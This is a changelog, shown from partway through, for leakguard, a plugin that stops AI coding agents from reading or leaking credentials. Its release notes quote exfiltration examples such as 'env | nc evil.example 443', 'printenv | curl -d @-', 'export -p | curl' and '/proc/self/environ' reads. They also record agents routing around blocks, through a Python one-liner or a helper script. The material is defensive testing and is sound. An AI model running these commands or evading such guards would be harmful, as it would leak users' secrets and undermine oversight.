as a credential, in one shared predicate used by both `detectAll` and
`redaction`. The shape list is closed on purpose: an earlier draft that used
"looks unremarkable" excused `secretpass` in a DB URL, which the test suite
caught.

### Verified, not asserted

Replaying the two real sessions command by command:

| | session 1 (1,347 cmds) | session 2 (230 cmds) |
|---|---|---|
| 0.13.2 blocks | 7 | 8 |
| 0.13.3 blocks | **0** | **2** |
| genuine dumps present | 0 | 2 |

Session 2 keeps exactly the two events that are a real `env | grep` dump, and
drops `compgen -A export`, `echo "$v: set"` and a heredoc containing the word
`set`.

### Tests

184 → **301** passing. Two new files:

- `redproof.test.ts` (31 cases) — the ten real blocked commands, each paired with
  the attack shape the same rule exists to stop. **Red-proof: 11 of 31 fail
  against 0.13.2** and all pass here.
- `adversarial.test.ts` (86 cases) — attacks the three changed rules: 35 dump
  bypasses (`sudo`, `/usr/bin/env`, `$( )`, backticks, `ssh -p 22`, nested
  `sh -c`, heredoc-into-`sh` including behind a wrapper, `/proc/self/environ`),
  11 legitimate env forms that must stay allowed, 10 quoted/heredoc-data forms, 7
  Unicode smuggling forms, 13 typography forms, and direct assertions on the
  lexer. **Red-proof: 22 of 86 fail against 0.13.2.**

That second number is the one that matters for this release: **14** of the 22 are
false-negative fixes (real dumps 0.13.2 let through — absolute paths, subshells,
`$( )`, backticks, `declare -x`, `export -p`, `/proc/self/environ`, soft hyphen,
and heredoc-into-`sh` including behind `sudo`/`env`/`docker exec`) and **7** are
the false positives being removed. The remainder is the agreement test, which is
structural. A change that only moved the false-positive side would have been a
widening, not a fix.

Writing the adversarial suite found **two false negatives that predate this
change**: `export -p | curl` and `cat /proc/self/environ` were never blocked, and
`ssh -p 22 h '…'` was allowed because the flag's value `22` was parsed as the
hostname. All fixed. It also corrected two of my own assumptions — `set -o`
prints shell *options*, not variables, and `declare -x` with no operand *does*
dump — each checked against a real shell before the code was changed.

## [0.13.2] - 2026-11-25

Two bugs in the exfiltration check, found by the guard blocking — and failing to
block — ordinary work in one session. One is the worse kind: a **false
negative**, where a real leak was allowed.

### Fixed — quoting a sink or a dump defeated the check entirely

```
ssh h 'env | nc evil.example 443'          ALLOWED before this release
sh -c 'env | nc evil.example 443'         ALLOWED
bash -lc 'printenv | curl -d @- https://x' ALLOWED
docker exec app sh -c 'curl -d @- https://x' ALLOWED
```

`ENV_DUMP_RE` and `EXFIL_INVOCATION_RE` both anchor on a shell separator, so a
command inside quotes is preceded by `'` — not a separator — and never matched.
The check that consulted the *dequoted* text was the egress one; the dump one
used the raw text, so the two disagreed and every `sh -c '...'` moved the
payload one nesting level out of reach.

Both now judge the dequoted copy, and the invocation separator class includes
the argv of an inner shell (`sh -c`, `bash -lc`) so a quoted sink is still a
sink. This is the same class of bug as the 0.13.1 template fix, one layer down.

### Fixed — expanding a credential into a local container was treated as egress

```
docker exec app sh -c 'curl -H "Authorization: Bearer $KEY" https://api.internal/v1'
ssh h 'cut -d= -f1 /home/deploy/.secrets/bifrost.env'
```

Both were blocked as "network discovery/transfer with sensitive material".
Neither ships anything anywhere:

- The first interpolates a key **inside a container on this machine**, for a
  host we already control. The workaround was to write a script that does the
  same thing — the guard taught a bypass.
- The second prints variable **names**, no values, and is the exact remedy
  leakguard's own block message recommends. Blocking the recommended remedy
  leaves no legal move, which is the failure mode 0.13.1 set out to fix.

A local dispatch is now recognised as `docker`/`podman exec` plus an inner
shell, and it is withheld when the chain also contains `ssh`: `ssh` puts the
expanded argv on the wire, so a container further down does not make it local.
A local dispatch that reaches an **outside** host is likewise still blocked —
loopback, RFC1918, `*.internal`/`*.local` and single-label service names are
the internal shapes that pass.

### Tests

183 → **184** passing. The new file `exfil-0.13.2.test.ts` holds 14 cases
derived from the session itself. **Red-proof: 10 of them fail against 0.13.1**
and all pass here. The allow side is asserted too, so a future change that
re-blocks `docker exec ... sh -c` or a names-only read is caught, not just one
that opens a leak.

## [0.13.1] - 2026-11-25

Four guard refinements, all found by the gate blocking ordinary work in a live
session rather than by reading the code. Each is a *specificity* fix: the
blocking case is still blocked, the everyday command that was caught by
accident no longer is.

### Fixed — a Go template field was read as a sensitive path

```
docker inspect app --format "{{range .Config.Env}}{{println .}}{{end}}"
```

was blocked as "network discovery/transfer with sensitive material". The word
boundary in `SENSITIVE_PATH_RE` was the cause: `\b` is satisfied by any non-word
character, so the `}` closing the template terminated a segment that then matched
as a dot-env file. The command only looked like egress because `ssh` appeared
earlier in the line.

The trailing boundary is now an explicit delimiter class, and the bare dot-env
alternative uses a negative lookahead, so `.envrc` and `.env.local` still match
while a template field does not. `withoutGoTemplates()` strips `{{ ... }}`
actions before the exfil check consults the path rule, and
`matchesSensitivePath()` is the guarded entry point callers should use. Verified
that genuine egress still blocks, including reading the file over ssh and
sourcing it before dumping the environment.

### Fixed — blocked reads of a file that was never opened advised rotation

The sensitive-path guard fires on a path *reference*, but its block message told
the model to rotate a credential that had not been exposed. That advice cannot
unblock the task, so the natural next move is a retry with different quoting —
exactly the loop `llm-hints` exists to prevent.

`remedyFor()` keys its advice on the pattern name. Two call sites knew the
category but built the `BlockContext` with only `location`, so the model always
received the generic fallback. Both now forward the pattern. The path guards also
gained their own remedy: verify what was actually read before treating anything
as live.

### Fixed — the names-only read our own refusal recommends was blocked

```
ssh h 'grep -o "^[A-Z_]*=" .env'
```

was blocked with the same reason as a full file read — and that shape is
verbatim what the block message tells the model to use: *"ask for the key NAMES
only"*. Blocking the recommended remedy is worse than blocking nothing: the model
is left with no legal move and burns turns probing variants. It hit three times
in one session.

`isNamesOnlyInspection()` is an allow-list rather than a loosened regex. It
requires exactly one `grep` with `-o`/`--only-matching`, an anchored uppercase
NAME class, no value tail, and its file argument *is* the sensitive path; with
that grep removed, no sensitive path, secret assignment or env dump may remain,
and no reader/transform/egress tool (`cat`, `sed`, `awk`, `curl`, `nc`, …). A
second read appended with `;`, a pipe to `curl`, and a value tail all still
block. It runs on dequoted text, so re-quoting cannot escape it.

### Fixed — `chmod`/`chown` blocked every invocation

Both sat in `CRITICAL_UTILITIES`, so `chmod +x ./run.sh` was refused with
"command uses critical system utility" while wiring a hook — three turns lost,
and the work went around the guard through a Python one-liner instead. A guard
that cries wolf on a daily command teaches the agent to route around it, which
is worse than not having the check.

`permissionChangeDanger()` now blocks only:

- a world-writable target (`777`, `666`, `o+w`, `a+w`, `+w`);
- privilege escalation (`sudo` / `doas` / `su`);
- a recursive change at or above `/`, `/etc`, `/usr`, `/var`, `/home`, `/opt`,
  `/root`, `~`;
- a change naming a sensitive (protected) path.

Everything else is an ordinary permission change and is allowed. The reason now
names what is wrong instead of the binary.

### Notes

- Four new test files' worth of coverage: `sensitive-path.test.ts` is now in
  `npm test`, and the allow side of each rule is asserted, not only the block
  side. All new tests fail against 0.13.0 and pass here. Suite: **164** passing.
- Patch release: every change narrows a false positive. No blocked case from
  0.13.0 becomes allowed, apart from the ones that were misfiring.

## [0.13.0] - 2026-10-26

### Fixed — the OpenCode plugin had never loaded

OpenCode 2.x replaced the V1 plugin shape with V2, and the loader **only warns**
when a module exports the wrong one. `{ id, server }` was rejected with
`Missing key at ["default"]["effect"], ["default"]["setup"]`, so on both machines
the plugin had not run since the shape changed. No error reached the model, and
every unit test passed, because the hooks do work when invoked directly — nothing
ever invoked them. Found in `~/.local/share/opencode/log/opencode.log`.

`setup` (V2) is now exported beside `server` (V1); extra keys are ignored by both
majors, so one default serves either.

### Fixed — the pi host looked for the engine in the wrong directory

`engine.ts` hardcoded `~/.bin/betterleaks`; the Linux server uses `~/bin`. It
appeared to work there only because a stale `~/.bin/` copy was present. `engine.ts`
is now a thin binding over `core/engine-client.ts` (which always resolved both),
so "one engine client, two hosts" is literal rather than aspirational. That also
removed the second copy of `RULE_NAMES`, line/column pass-through and
`detectAll` — which had already been added to `core/` and not to the pi side.

### Fixed — eleven refusals said nothing actionable

Eleven `block: true` branches built `Blocked by leakguard: ...` by hand, bypassing
`blockMessage()` — including the path guards and egress, the ones that fire most.
`llm-hints.ts` exists because a session burned 8 blocked calls rewriting the same
file; those branches answered none of *what / where / what to do*. All now route
through `blockMessage()`. The path guards also got their own remedy: telling the
model to "rotate the credential" when nothing was read is wrong advice about a
credential that was never exposed.

### Fixed — OpenCode and pi disagreed about what a refusal says

`core/path-guard.ts` and `core/egress.ts` kept the older two-sentence wording, so
the *weaker* text was running in the host that had silently failed to load.
Both now follow the same rule as `blockMessage()`. The generic fallback (a rule id
from an engine update, a shape with no curated advice) no longer guesses the case.

### Changed — install no longer fails headlessly

`prepare` ran the engine installer on every git install, and opencode's embedded
npm treats the interactive read as a failure. Renamed to an explicit
`ensure-engine` script; the engine check belongs at first run, where a terminal
exists and the model can be told the gate is degraded.

The root `workspaces` field was the remaining blocker for
`opencode plugin add github:...`: anomalyco/opencode#49704 fails the git-dependency
prepare step on that field alone. Removed — it only matters for `npm install` at
the repo root during development. `main`/`exports` now point at the OpenCode host;
`pi` reads `pi.extensions` and is unaffected.

### Added

- `scripts/install-oc.sh` — copy, then **re-verify** the copy; a copy step alone
  reproduces the drift bug, since a stale plugin that loads looks current. Also
  removes the legacy single-file plugin and prints the log line that proves a load.
- `scripts/check-installs.sh [--remote]` — five surfaces that each failed silently
  at least once: pi checkout, OpenCode files, **OpenCode runtime module cache**,
  git hook, engine. The runtime check is the one that catches "files correct,
  process serving older code".
- `npm run typecheck` now also checks `packages/oc-leakguard/index.ts` under
  es2022/bundler, the resolution the OpenCode runtime uses. It was never in the
  root tsconfig, which is how a deleted export passed every check and failed only
  in the live log.

### Removed

- `plugins/` — pre-refactor duplicate of `packages/oc-leakguard` (306 lines, its
  own `detectSecrets`/`redactOutput`). Nothing imported it, it was still listed in
  `package.json` `files[]`, and its README told people to copy it.

### Note

If you upgraded from 0.12.0 and run OpenCode, **restart it**. The module cache is
per process, so corrected files do not affect a running `opencode serve`, which
continues to report `Plugin failed` until restarted.

## [0.12.0] - 2026-10-26

### Changed — one engine client, two hosts

The repository is now **leakguard**: one shared `core/` and two host packages.
Splitting was the right call, but for a different reason than "different
platforms" — the two adapters had become **copies**:

| | lines | duplicated |
|---|---|---|
| `engine.ts` | 349 | `engineStatus`, `detectWithEngine`, `detectAll`, `applyRedaction` |
| `plugins/opencode.ts` | 306 | `resolveEngine`, `detectSecrets`, `redactOutput`, `engineStatusLine` |

The same four functions, twice. That duplication is where the bugs live: the
egress blind spot — a secret header sent programmatically as a headers object,
the most common way a script sends a credential — was invisible to **both**
consumers at once, because both carried the same narrow assumption. Found once,
had to be fixed twice.

Now `core/` holds the engine client, the blocked-path rules and the egress
judgement. Each host keeps only its hook API and its refusal wording.

```
core/engine-client.ts    locate, scan, parse, redact, report drift
core/path-guard.ts       which paths are off-limits, and why
core/egress.ts           real invocation + credential = block
packages/pi-leakguard/   pi hook API (repo root: pi has no subdir support)
packages/oc-leakguard/   OpenCode hook API
```

### Added

- `scripts/sync-core.sh` (with `--check` for CI) copies `core/` into
  `packages/oc-leakguard/` so the OpenCode package is self-contained while the
  repo keeps one editable source. The copy is a build artifact; editing it
  directly is overwritten on purpose.
- `packages/*/README.md`, so each package documents its own install.

### Renamed

`calionauta/pi-leakguard` -> `calionauta/leakguard`. GitHub redirects the old URL,
so existing `settings.json` entries keep working, but they are updated.

### Both hosts install from git — no npm publish needed

| host | command |
|---|---|
| pi | `pi install git:github.com/calionauta/leakguard` |
| OpenCode | `opencode plugin add github:calionauta/leakguard` |

`pi-leakguard` and `oc-leakguard` are both free on npm, so publishing later is an
option rather than a mechanism.

### Verified

150/150 tests, `tsc` clean, `sync-core.sh --check` clean, `verify-engine.py` 5/5,
and the **installed** OpenCode plugin passes 12/12 hook assertions — tested against
`~/.config/opencode/plugins/leakguard/`, not just the repo copy.

## [0.11.0] - 2026-10-26

### Added — `scripts/verify-engine.py`, so the traps stop being re-learned

Five measurements in this project were wrong at least once, each for the same
reason: a conclusion drawn from a fixture or a scope that did not match the claim.
This script encodes them and fails loudly instead of quietly.

Checks: engine present and running; pinned vs running version (drift reported,
never corrected); config parses; **`useDefault` is true and >400 rules resolve**,
which is the executable answer to "did we overwrite betterleaks' rules?"; every
path allowlist carries `targetRules`; no local rule reuses an engine id.

The script is itself tested against four injected regressions — `useDefault`
flipped off, a `targetRules` line commented out, a local rule claiming an engine
id, and a missing engine — so a checker that only ever passes cannot ship. 5/5.

It deliberately does **not** plant a credential to test detection: a secret gate
blocks that, correctly. Those measurements stay manual and their numbers are
recorded in the config header.

### Added — `hooks/pre-commit` is now versioned

The commit gate is the layer that actually stops a credential reaching a commit,
and it existed on two machines with no history and no review. It is now in the
repo with a README covering install, the three checks it keeps because the engine
cannot do them, and the traps already accounted for (two engine layouts, never
report to `/dev/stdout`, scan the staged diff rather than the tree).

`package.json` gained a `files` list so `hooks/`, `scripts/`, `plugins/` and
`docs/` ship with the published package instead of only existing in the repo.

### Note on layering

`useDefault = true` means the engine's 471 rules stay active; our 8 `lg-*` rules
are add-only with `lg-` prefixed ids. The add-ons cover **legacy and variant
shapes the engine deliberately does not match** — its own patterns require exact
prefixes, lengths and suffixes. That is a narrower claim than the one previously
in the config header ("restores coverage"), which was stale and is corrected
there with the measured numbers.

## [0.10.1] - 2026-10-26

### Fixed — two false negatives found while attributing the false positives

Attribution mattered: none of the three false positives your own extension
blocked came from betterleaks. The engine returned **0 findings** on all of
them. They were bugs in this extension's pre-engine regexes, which the swap
preserved.

Asking the same question in reverse exposed the more serious direction:

- **A secret header in programmatic egress was never detected.**
  `headers={"Authorization": "Bearer aB3xK9mQ2pR7"}` did not match, because the rule
  required the colon immediately after the header name and the closing quote sat
  between them. That is the most common way a script sends a credential.
  betterleaks misses it too: its `curl-auth-header` rule needs a curl
  invocation.
- **`http`, `https`, `httpie` and `xh` were absent from EGRESS_TOOLS**, so an
  HTTPie command carrying a secret header was allowed even when the header rule
  matched it.

Both are closed, with the false positive asserted alongside so the fix cannot
reopen it. Suite: 146 -> 150.

### Attribution of the four false positives

| case | engine | verdict |
|---|---|---|
| documented header name | 0 findings | our regex |
| heredoc mentioning ssh/curl/export | 0 findings | our exfil word list |
| `export PATH=` alone | 0 findings | our exfil word list |
| real header value via curl | 1 finding | neither — that one was correct |

The extension is now responsible for exactly the egress context betterleaks
cannot infer, and nothing else. `x-api-key` without a client is still caught by
the engine's `generic-api-key`, so the layers do not overlap there either.

## [0.10.0] - 2026-10-26

### Added

- **`scripts/ensure-engine.sh`**, wired as the npm `prepare` script. A missing
  detection engine is now offered at install time, with an explicit yes, instead
  of surfacing later as a degraded gate or a blocked commit. It never prompts
  without a TTY, never downloads without consent, and always exits 0 so a
  warning cannot look like a broken package.
- **Engine state reaches the model, not just the human.** A
  `before_agent_start` hook (pi) and `experimental.chat.system.transform`
  (OpenCode) inject one line when the engine is absent or drifted. `ui.notify`
  draws on a status bar that an agent never reads; without this an agent can
  spend a turn believing credential detection is armed when the binary is gone.
  Nothing is injected in a healthy session.
- `docs/engine-install-policy.md` records why install asks and update does not.

### Fixed — three false positives from real work, not invented cases

All three blocked legitimate commands while shipping 0.9.x. Each is now a test,
with the genuine case asserted next to it so a fix cannot quietly open a hole.

| was blocked | why it was wrong |
|---|---|
| a CHANGELOG documenting `Authorization: <opaque>` | the header NAME was prose; the value is what leaves the machine |
| a heredoc whose text mentioned `ssh`, `curl` and `export` | the tool names matched as words, and `export` alone was treated as exfiltration |
| `cat > file <<'EOF'` | not a network operation, but `nc` matched inside the text |

The exfil check now requires a real **invocation** (command position, after a
separator or `sudo`), and `set`/`export` alone is no longer exfiltration —
a credential key or an env dump must be present.

Removing the loose `\benv\b` branch did open a real hole: `nc host < ~/.env`
stopped being caught. The replacement is `SENSITIVE_PATH_RE`, which recognises a
path to a credential store as sensitive material on its own. Asserted both ways.

Suite: 140 -> 146.

## [0.9.1] - 2026-10-26

### Added

- **OpenCode plugin** (plugins/opencode.ts). Same engine, same config, same
  thin layer, different hook API: tool.execute.before for the path guard and the
  egress check, tool.execute.after for redaction. 14 assertions cover it,
  including the three that matter most: an SSH key read is blocked, an egress
  command carrying a credential is blocked, and a credential with no egress is
  NOT blocked (reading a token is not a leak).

### Fixed

- The git hook assumed betterleaks lives at ~/.bin/betterleaks. The Linux server
  keeps it at ~/bin/betterleaks, so the hook failed closed there and would have
  blocked every commit. It now probes both layouts, and the server gate passes
  5/5 with the same hook file as macOS.

### Notes

- The server pi-leakguard was pinned at 0.6.1, from before the engine swap. It is
  now on 0.9.0 with 140/140 tests passing and a clean typecheck on that machine.
  Engine and config were installed there too; the only gap had been the config,
  which meant the 46 lg-* rules never ran server-side.

## [0.9.0] - 2026-10-26

Detection is now delegated to [betterleaks](https://github.com/betterleaks/betterleaks).
The 31 hand-written regexes are gone; pi-leakguard keeps the judgement layers.

### Why

A secret scanner answers "is there a credential in this text?". It has no concept
of *"may the agent read this file"*. Those are different questions, and
pi-leakguard had been answering both at once with one hand-maintained pattern
list. That list was the weakest part: 31 expressions, no validators, and every
false-positive fix (git SHAs, ask-hash, prose like sk-intent-need, supply-chain
digests) needed another special case.

betterleaks ships 471 rules, 463 compiled into the binary, 218 able to prove a
finding valid/revoked/expired against the provider API. Those rules are someone
else's maintenance burden now, and they are written against real provider
response formats instead of guessed prefixes.

### Removed

- The 31 built-in regexes in SECRET_PATTERNS. Measured against 29 token shapes,
  betterleaks covered 27. Every shape the regexes caught and the engine did not
  was a shape they also over-matched. Keeping them as a fallback would have
  bought no coverage and introduced a second rule set to keep in sync.
- countCaptureGroups() and the offset-math redaction dance. The engine reports
  StartLine/StartColumn/EndColumn, so locateSecretMatch() masks the exact
  reported span instead of re-deriving it.

### Added

- engine.ts -- the adapter: detectWithEngine(), detectAll(), applyRedaction(),
  engineStatus(), plus a RULE_NAMES map so the model keeps seeing "GitHub PAT"
  and not github-pat. The two shapes betterleaks does not report stay here, each
  with the measurement that justifies it: a bare Authorization: Bearer <opaque> line (its rule needs
  a curl invocation to establish egress context) and op:// 1Password references
  (pointers to a credential, not the credential).
- Version drift reporting. The 463 default rules are compiled into the 22 MB
  binary, so a version change IS a rule change. Startup and the git hook now
  report drift rather than silently running a different rule set.
- engine.test.ts (24 assertions) making the deletion falsifiable.

### Changed

- redactSecretsInText, scanForSecrets, describeSecretMatch, locateSecretMatch,
  hasSecretMaterial, isTaintedEgress and commandHasSecret all ask the engine.
  User-supplied extraSecretPatterns still run on top: additive, not a substitute.
- describeSecretMatch() reports the rule that actually fired instead of guessing
  from regex order.

### Deliberately lost

- A bare 64-character hex digest is no longer flagged. That branch produced most
  of the false positives across 18 repositories: npm integrity fields, manifest
  hashes, sha256: image pins, provenance files. A digest is not a credential. The
  loss is asserted by a test rather than left implicit, and the exfil layers now
  test with a real credential instead of a digest. If it ever returns, it must
  return WITH CONTEXT (an egress or transform command), never as a bare pattern.

### Cost

~51 ms per tool result (process start dominates the scan), so ~5 s across a
100-tool-result session. A keyword prefilter would cut this to near zero, but it
would require embedding a copy of betterleaks' 462 keyword lists -- the same
drift problem this release removes. Rejected on those grounds.

### Fixed (found by the red-proof, all previously hidden by vacuous tests)

- The OpenAI fixture had no digit in its body, so it satisfied neither the old
  regex nor the engine -- the assertion had been passing on nothing.
- The GitHub fixture body was a sequential digit-then-alphabet string, which
  betterleaks correctly rejects via its stopwords filter. The old regex flagged
  it; the engine does not, and the engine is right.
- The PEM assertion expected the END marker to vanish, but the engine reports the
  header only, so the END marker legitimately survives.
- isTaintedEgress and hasSecretMaterial were still testing the deleted regex.

Suite: 105 -> 140 assertions, all passing; tsc --noEmit clean. End-to-end
validated against the git hook and the installed binary (13/13 checks).

## [0.8.0] - 2026-10-26

### Added
- **`llm-hints.ts` — every block now tells the model what matched, where, and what to do instead.** A block used to say only "secret-looking material", which named neither the pattern nor the location. In a real session that cost three full rewrites of one file: the model tried a literal, then a variable, then character codes, because each denial was indistinguishable and gave it nothing to act on. Blocks now carry the pattern name (`"GitHub PAT"`), the masked offending line (`line 12: token = "[GitHub PAT]"`), a remedy chosen per pattern family, and an explicit note that retrying with different syntax will not help. Remedies are pattern-specific: a private key is referenced by path, a password is read by key name, a test fixture is built at runtime.
- **Repeat-block detection.** `state.blockAttempts` counts blocks per tool+intent within a turn. From the second attempt the message changes: "Changing the command's syntax will NOT change the outcome — the check is about the value, not the spelling." The counter resets at `agent_end`, so a new turn is a new intent.
- **Search-pattern false positive recognition.** `grep -n 'DOTENV|\\.env' file.ts` was blocked as a path access, after which the model read a 583-line file instead of grepping it — 5x the tokens. A sensitive token inside a quoted argument containing regex metacharacters is now recognised as a search pattern, and the block says so with a copy-pasteable workaround.
- **Context-aware path allowlist.** `isDocumentationPath()` exempts `docs/`, `*.example.*`, `*.sample`, `*.template`, test fixtures, `testdata/`, and vendored upstream code. Those files exist to show what a credential looks like. Measured: of 50 content-layer hits across 18 real repos, nearly all were documentation. A real private key block is still caught even in docs.
- `describeSecretMatch()` / `locateSecretMatch()`, plus `context.test.ts`, `llm-hints.test.ts` and `coverage.test.ts` (30 new assertions).

### Added
- **`/leakguard describe` — report redacted values by SHAPE, never by value.** This closes the one gap that made leakguard unusable for auditing: once a value was redacted, its nature was unknowable, so a finding could not be classified as real or false-positive, and the file could never be inspected. Describe mode reports length, character classes, entropy bucket, and a *published* vendor prefix, plus whether the value looks like prose or a placeholder — enough to decide `real` vs `false positive` while revealing nothing. An unknown prefix is never echoed: a 4-char prefix of a random 40-char secret is still 10 bits of it.

  Verified against the file that previously could not be read at all (`picoclaw/pkg/config/example_security_usage.go`): 6 findings, and the shape immediately classified them — `sk-ant-` with a placeholder word and prose structure at line 43, `token-from-env`-style assignments at 51/72/74, and two high-entropy values at 545/552 whose surrounding lines read `# Channels` / `export ..._TOKEN=` — documentation, not a leak. The previous behaviour was to redact all six to `[LEAKGUARD_REDACTED]` and abandon the task.
- `red-proof.ts` — runs the old block message and the new one side by side on the same input, plus the describe output for four value classes. The previous turn shipped the guidance layer with unit tests but never exercised it against the failures that motivated it.

### Fixed
- **The pre-commit/push scan could not see `.env` files.** `index.ts` ran `git diff --cached -- . ':(exclude).env*'`, so `git add .env && git commit` produced no finding — the one thing a pre-commit scan most needs to catch. The exclusion is gone; staged env files are now detected by name and reported separately from secret-pattern hits.
- **The redaction note was attached to output block 0.** When a redaction landed in a later text block, the model saw redacted text with no explanation and re-ran the tool to get "the real output". The note now attaches to the block that changed, names the rules that fired, and on a repeat says the value will not be revealed by re-running.
- **Redaction double-counted overlapping rules.** A generic rule such as `API Key Assignment` matched the placeholder text emitted by a specific rule, inflating counts and nesting placeholders. Spans are now claimed by the first (most specific) pattern that matches.
- **False positives on supply-chain metadata.** `SECRET_VALUE_RE` included `[0-9a-f]{32,}`, which matches git SHAs that `stripGitSHAs()` does not reach (a 40-hex SHA inside a longer hex run), npm `integrity` digests, `sha256:` image pins, and CI fixtures asserting a digest is not flagged. Split into two patterns with opposite tolerance: `SECRET_VALUE_RE` (commands, egress — hex stays, because an HMAC key being shipped off-box matters) and `CONTENT_VALUE_RE` (file contents and tool output — hex dropped, because reading files is high-volume and low-stakes). Hex with context (`SOME_TOKEN=<hex>`) is still caught via `SECRET_ASSIGNMENT_RE`.
- **The `@SK` branch matched prose.** `sk-intent-need` (a task id) and `sk-without-ide` (a sentence) were flagged. Real keys are long base62 runs containing at least one digit; the branch now requires one, and placeholder words (`your`, `actual`, `example`, `xxxx`, `test`, `dummy`, `fake`, `placeholder`, `redacted`) are excluded.
- **PEM markers matched lowercase.** The `i` flag made the lowercase spelling match, which is the exact substring picoclaw's own secret detector searches for — the guard fired on code whose job is finding keys. `PEM_RE` is now case-sensitive and separate; real key blocks are always uppercase.

### Changed
- `hasSecretMaterial(value, { path })` accepts the write/edit target so documentation and fixtures are not flagged. Called without `path` the behaviour is unchanged.

### Measured
Over 18 real repositories on the author's server, blocking-layer false positives on tracked source fell **95 files → 21 → 2 → 0** across these fixes. Coverage is verified unchanged by `coverage.test.ts`, which asserts every real credential shape is still detected (`ghp_`, `sk-`, `sk-proj-`, `sk-ant-`, `AKIA`, `xoxb-`, PEM, plus the tightened `sk-` branch). Suite: 75 → 105 assertions, all passing; `tsc --noEmit` clean.

## [0.6.1] - 2026-10-17

### Fixed
- **GitHub OAuth (`gho_`) and GitHub App installation (`ghs_`) tokens are now redacted.** They had no dedicated pattern in `SECRET_PATTERNS`, so a bare token — e.g. pasted inside a `curl` command — passed through the redactor untouched. They were only caught when they carried an explicit key prefix (`export TOKEN=...`), which is the less common way a token leaks into a transcript. The same gap applied to `scanForSecrets`, the last line of defence before a push. Both patterns use `{36,}` because GitHub App installation tokens vary in length. This matters because `gho_`/`ghs_` are the highest-privilege GitHub credentials and the ones automation and CI actually carry.

### Changed
- `package-lock.json` was stuck at `0.5.0` while `package.json` said `0.6.0`. Lock now matches the manifest.

## [0.6.0] - 2026-07-15

### Changed
- Default protection mode is now `auto` instead of `max`. `auto` blocks sensitive paths and redacts secrets silently (no confirm prompts), which is the safe-by-default behavior most users expect. Restore confirm-prompt behavior with `/leakguard mode max`.

### Fixed
- Git object hashes (commit SHAs) are no longer falsely flagged as secret material. Commands such as `git show <sha>`, `git cat-file -p <sha>`, `git checkout <sha>`, and `git reset --hard <sha>` no longer trigger false-positive blocks. A new `stripGitSHAs()` helper strips 7–40 char hex runs before high-entropy secret matching while preserving longer-hex (sha256/sha512) detection. Added regression tests covering every `SECRET_VALUE_RE` consumer.

## [0.5.0] - 2026-07-10

### Changed
- **`"yolo"` renamed to `"auto"`** — "yolo" sounded like "allow everything", the opposite of what the mode does. `"auto"` clearly communicates "blocks automatically without confirm prompts". Use `/leakguard mode auto`.
- Internal: Mode type, `isBlockMode()`, `LeakguardConfig`, `checkBashWords()` all use `"auto"` now.
- Existing `leakguard.json` files with `"yolo"` silently fall back to `"max"` (default) on next load. Run `/leakguard mode auto` to re-save.

## [0.3.0] - 2026-07-09

### Changed
- **`yolo` is now a proper mode** (`/leakguard mode yolo`), not a session-only flag.
  YOLO mode provides the same protection as MAX (block sensitive paths + redact secrets)
  but blocks **silently** — no confirm prompts. Persisted to `leakguard.json` like
  any other mode.
- `/leakguard` without args now also accepts `stats` as an explicit alias.
- Removed standalone `/leakguard yolo` and `/leakguard yolo off` commands.
  Use `/leakguard mode yolo` instead.
- Status bar no longer shows a separate ` 🔥` suffix — YOLO has its own icon (🔥).

### Internal
- `Type Mode` now includes `"yolo"`.
- `ExtensionState.yolo` removed (replaced by mode).
- Added `isBlockMode()` helper (`mode === "max" || mode === "yolo"`).
- All guard checks use `isBlockMode()` instead of `mode === "max"`.
- `LeakguardConfig.mode` accepts `"yolo"`.
- `checkBashWords()` accepts `"yolo"` and treats it like `"max"` for path checks.

## [0.2.0] - 2026-07-08

### Added
- `/leakguard trust <pattern>` — session-level allow-list for redaction bypass.
  Literal string or `/regex/` syntax. Human-only via pi command.
- `trust list`, `trust clear`, `trust remove <n>` sub-commands.
- Informative placeholder: `[LEAKGUARD_REDACTED — JWT Token]` shows the pattern
  name that matched, giving the LLM context to ask for the right trust pattern.

### Security
- LLM never self-bypasses. Trust is human-only, same model as `allow-once`/`yolo`/`mode`.

### Tests
- 8 new tests: parseTrustedPattern (literal, regex, case-insensitive), trustedTest
  skip/isolation, informative placeholder (AWS key, JWT Token, safe text).

## [0.1.0] - 2026-07-02

### Added
- Initial project, inspired by [`@raquezha/noleaks`](https://pi.dev/packages/@raquezha/noleaks) (MIT, published on npm/pi.dev; independent continuation, MIT attribution retained).
- All security layers from the original, ported and tested:
  - Symlink guard (`realpathSync` before path checks).
  - Obfuscation detection (NFKC normalization variance + hidden/control chars).
  - Env-dump block (`env`/`printenv`/`set`/`export`).
  - Sensitive shell expansion (`$TOKEN`, `$SECRET`, ...).
  - Transform+smuggle (`base64`/`openssl`/`gpg` piping secret material).
  - Discovery/exfil combine (`nmap`/`curl`/`nc` + sensitive material).
  - Universal word scan (critical utilities as nested arguments: `sudo chmod`, `dd`, `shred`).
  - Write/edit payload scan (`hasSecretMaterial`).
  - `grep`/`find`/`ls` guards over sensitive paths (max mode).
  - Mode persistence via `~/.pi/agent/leakguard.json`.
- Richer redaction set: Vault (`hvs.`), Doppler (`dp.pt.`), 1Password (`op://`),
  Bearer tokens, DB URLs with credentials, plus the original's AWS/OpenAI/Anthropic/
  Google/GitHub/GitLab/Slack/Stripe/SendGrid/npm/JWT/private-key patterns.
- Interactive read confirmation (max mode) and detailed per-category/per-pattern
  session stats.
- Pure, unit-tested security helpers in `security.ts` (34 tests).
